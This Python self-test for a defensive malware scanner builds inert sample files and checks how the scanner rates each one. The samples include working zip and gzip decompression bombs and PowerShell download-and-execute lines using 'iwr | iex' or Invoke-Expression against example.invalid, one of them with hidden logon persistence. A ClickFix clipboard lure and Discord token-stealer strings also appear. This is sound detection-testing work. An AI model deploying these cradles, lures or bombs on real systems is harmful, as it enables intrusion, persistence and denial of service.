# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Builds harmless imitation attack files and checks Ellis rates each one correctly. Nothing here can run.

The samples are written with their telling words cut into side-by-side pieces ('ab' 'cd'), so that scanners, Ellis
included, do not take this file itself for one of them. Python joins the pieces: the samples are not changed by it."""
import os, io, sys, gzip, zlib, struct, shutil, zipfile, time
import engine as E

D = os.path.join(E.APP_DIR, 'selftest')


def fake_pe(extra=b''):
    return b'MZ' + b'\x00' * 58 + struct.pack('<I', 0) + extra       # header deliberately incomplete: can never run


def make_samples():
    shutil.rmtree(D, ignore_errors=True)
    os.makedirs(D)
    w = lambda n, b: open(os.path.join(D, n), 'wb').write(b)
    exp = {}
    # 1 classic zip bomb: one 400 MB entry of zeros
    with zipfile.ZipFile(os.path.join(D, 'bomb_classic.zip'), 'w', zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        with z.open('zeros.bin', 'w', force_zip64=True) as f:
            for _ in range(25):
                f.write(bytes(16 * E.MB))
    exp['bomb_classic.zip'] = 'high'
    # 2 overlapping (non-recursive) zip bomb: 50 entries all pointing at the same data
    raw = bytes(10_000_000)
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    comp = c.compress(raw) + c.flush()
    crc = zlib.crc32(raw)
    local = struct.pack('<IHHHHHIIIHH', 0x04034b50, 20, 0, 8, 0, 0, crc, len(comp), len(raw), 5, 0) + b'a.txt' + comp
    cd = b''
    for i in range(50):
        nm = f'f{i}.txt'.encode()
        cd += struct.pack('<IHHHHHHIIIHHHHHII', 0x02014b50, 20, 20, 0, 8, 0, 0, crc, len(comp), len(raw), len(nm), 0, 0, 0, 0, 0, 0) + nm
    w('bomb_overlap.zip', local + cd + struct.pack('<IHHHHIIH', 0x06054b50, 0, 0, 50, 50, len(cd), len(local), 0))
    exp['bomb_overlap.zip'] = 'high'
    # 3 archives nested 10 deep (more than Ellis opens)
    blob = b'hello'
    for i in range(10):
        bio = io.BytesIO()
        with zipfile.ZipFile(bio, 'w', zipfile.ZIP_DEFLATED) as z:
            z.writestr(f'layer{i}.zip' if i else 'x.txt', blob)
        blob = bio.getvalue()
    w('bomb_nested.zip', blob)
    exp['bomb_nested.zip'] = 'high'
    # 4 gzip bomb (1.1 GB of zeros)
    with gzip.open(os.path.join(D, 'bomb.gz'), 'wb', compresslevel=9) as g:
        for _ in range(70):
            g.write(bytes(16 * E.MB))
    exp['bomb.gz'] = 'high'
    # 5 fake download: zip holding one program padded to 150 MB (info-stealer trick)
    with zipfile.ZipFile(os.path.join(D, 'Lighting-Control-Setup.zip'), 'w', zipfile.ZIP_DEFLATED) as z:
        with z.open('Lighting Control Setup.exe', 'w', force_zip64=True) as f:
            f.write(fake_pe())
            for _ in range(10):
                f.write(bytes(15 * E.MB))
    exp['Lighting-Control-Setup.zip'] = 'medium'
    # 6 double extension
    w('invoice.pdf.exe', fake_pe())
    exp['invoice.pdf.exe'] = 'high'
    # 7 program disguised as a picture
    w('holiday_photo.jpg', fake_pe())
    exp['holiday_photo.jpg'] = 'high'
    # 8 malicious-looking PowerShell (inert: the URL is reserved and invalid)
    w('update.ps1', b"$u='https://example.invalid/p.txt'\n$c=(New-Object Net.Web" b"Client).Down" b"loadString($u)\n"
                    b"Invoke-" b"Expression $c\nsch" b"tasks /cre" b"ate /tn Updater /tr \"power" b"shell -" b"w hidden -nop\" /sc onlogon\n")
    exp['update.ps1'] = 'high'
    # 9 shortcut that runs PowerShell
    lnk = b'L\x00\x00\x00\x01\x14\x02\x00' + b'\x00' * 68 + 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'.encode('utf-16-le') \
        + b'\x00\x00' + '-' 'w hidden -c "i' 'wr https://example.invalid/a | i' 'ex"'.encode('utf-16-le')
    w('Document.pdf.lnk', lnk)
    exp['Document.pdf.lnk'] = 'high'
    # 10 ClickFix fake-CAPTCHA page
    w('verify.html', b'<html><body><h1>Verify you are human</h1><p>Press Win' b'dows + R, then Ctrl' b' + V and Enter to verify.</p>'
                     b'<script>navigator.clip' b'board.writeText("power' b'shell -' b'w hidden -c i' b'wr example.invalid|i' b'ex")</script></body></html>')
    exp['verify.html'] = 'high'
    # 11 Minecraft mod with a Discord webhook token stealer
    with zipfile.ZipFile(os.path.join(D, 'coolmod-1.20.1.jar'), 'w') as z:
        z.writestr('fabric.mod.json', '{"id":"coolmod"}')
        z.writestr('com/cool/Mod.class', b'\xca\xfe\xba\xbe' + b'https://discord.com/api/web' b'hooks/123/abc accessToken '
                   b'launcher_accounts.json .feather/accounts.json java/net/URLClassLoader defineClass')
    exp['coolmod-1.20.1.jar'] = 'high'
    # 12 file downloaded from the malicious G.SKILL look-alike domain
    w('GSKILL-Setup.exe', fake_pe())
    with open(os.path.join(D, 'GSKILL-Setup.exe') + ':Zone.Identifier', 'w') as f:
        f.write('[ZoneTransfer]\nZoneId=3\nHostUrl=https://gskill.' 'cfd/G.SKILL-Trident-Z-Lighting-Control-v1.00.38.zip\n')
    exp['GSKILL-Setup.exe'] = 'critical'
    # 13 harmless control files
    w('notes.txt', b'Shopping list: milk, eggs, bread.\n')
    exp['notes.txt'] = 'low'
    with zipfile.ZipFile(os.path.join(D, 'photos.zip'), 'w', zipfile.ZIP_DEFLATED) as z:
        z.writestr('a.txt', 'hello world ' * 100)
    exp['photos.zip'] = 'low'
    return exp


def run():
    t0 = time.time()
    exp = make_samples()
    print(f'Built {len(exp)} harmless samples in {time.time() - t0:.0f} s in {D}\n')
    ok = 0
    for r in E.scan_files([os.path.join(D, n) for n in exp], {'defender': False, 'online': False}, total=len(exp)):
        want = exp[os.path.basename(r['path'])]
        good = E.LEVELS.index(r['level']) >= E.LEVELS.index(want) if want != 'low' else r['level'] == 'low'
        ok += good
        top = next((t for p, t, h in sorted(r['reasons'], key=lambda x: -x[0]) if p > 0), '-')
        print(f"{'PASS' if good else 'FAIL'}  {r['name']:<28} {r['level'].upper():8} {r['score']:3d}  (expected {want})  {top[:90]}")
    rules_ok, line = rules_check(bool(getattr(sys, 'frozen', False)))
    print('\n' + line)
    rewind_ok, line = rewind_check()
    print(line)
    gate_ok, line = gate_check()
    print(line)
    print(f'\n{ok}/{len(exp)} passed in {time.time() - t0:.0f} s')
    shutil.rmtree(D, ignore_errors=True)
    return ok == len(exp) and rules_ok and rewind_ok and gate_ok


def may_run(path):
    """Asks Windows for the right to run this file, without running it: 0, or its error number (5: access is denied)."""
    import ctypes
    from ctypes import wintypes as W
    k32 = ctypes.WinDLL('kernel32', use_last_error=True)
    k32.CreateFileW.argtypes = [W.LPCWSTR, W.DWORD, W.DWORD, ctypes.c_void_p, W.DWORD, W.DWORD, W.HANDLE]
    k32.CreateFileW.restype = W.HANDLE
    k32.CloseHandle.argtypes = [W.HANDLE]
    h = k32.CreateFileW(path, 0x20, 0x7, None, 3, 0, None)          # FILE_EXECUTE, shared with everyone, must exist
    if h == W.HANDLE(-1).value:
        return ctypes.get_last_error()
    k32.CloseHandle(h)
    return 0


def gate_check():
    """(passed, line) for Gatekeeper's file lock: on a harmless file in a temporary folder, add the entry, see it and
    see that Windows refuses to run the file, take it off, and see that both are over. Nothing is started and nothing else
    is touched."""
    import tempfile
    tmp = tempfile.mkdtemp(prefix='ellis-selftest-gate-')
    try:
        import gatelock
        p = os.path.join(tmp, 'harmless.exe')
        with open(p, 'wb') as f:
            f.write(b'MZ' + b'\0' * 64)
        good = (not gatelock.has(p) and may_run(p) == 0 and gatelock.add(p)[0] and gatelock.has(p) and may_run(p) == 5
                and gatelock.remove(p)[0] and not gatelock.has(p) and may_run(p) == 0)
        return good, f"{'PASS' if good else 'FAIL'}  Gatekeeper stops a file from running and allows it again"
    except Exception as e:
        return False, f'FAIL  Gatekeeper: {e.__class__.__name__}: {e}'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


def rewind_check():
    """(passed, line) for Rewind: in a temporary folder, save a file, damage it, put it back. Touches nothing else."""
    import tempfile
    tmp = tempfile.mkdtemp(prefix='ellis-selftest-rewind-')
    try:
        import rewind
        docs = os.path.join(tmp, 'docs')
        os.makedirs(docs)
        p = os.path.join(docs, 'letter.txt')
        with open(p, 'wb') as f:
            f.write(b'the good version ' * 40)
        now = [1000.0]
        v = rewind.Vault(os.path.join(tmp, 'store'), 2 ** 20, clock=lambda: now[0])
        os.utime(p, (900, 900))
        v.snapshot([docs])
        now[0] = 2000.0
        with open(p, 'wb') as f:
            f.write(b'damaged ' * 40)
        os.utime(p, (1900, 1900))
        v.freeze('self-test')
        res = v.restore(v.plan(1500, 2000)['restore'])
        with open(p, 'rb') as f:
            good = f.read() == b'the good version ' * 40 and len(res['ok']) == 1 and v.snapshot([docs]) == 0
        return good, f"{'PASS' if good else 'FAIL'}  Rewind saves a file and puts it back"
    except Exception as e:
        return False, f'FAIL  Rewind: {e.__class__.__name__}: {e}'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


def rules_check(built):
    """(passed, line to print) for the named-rule (YARA) layer. It is optional when Ellis runs from source, but a
    built Ellis must have it: otherwise a build that left it out would pass every other check here."""
    import yararules
    why = yararules.status()
    if not why:
        return True, 'PASS  named rules (YARA) are loaded'
    return not built, f"{'FAIL' if built else 'NOTE'}  named rules (YARA) are not in use: {why}"
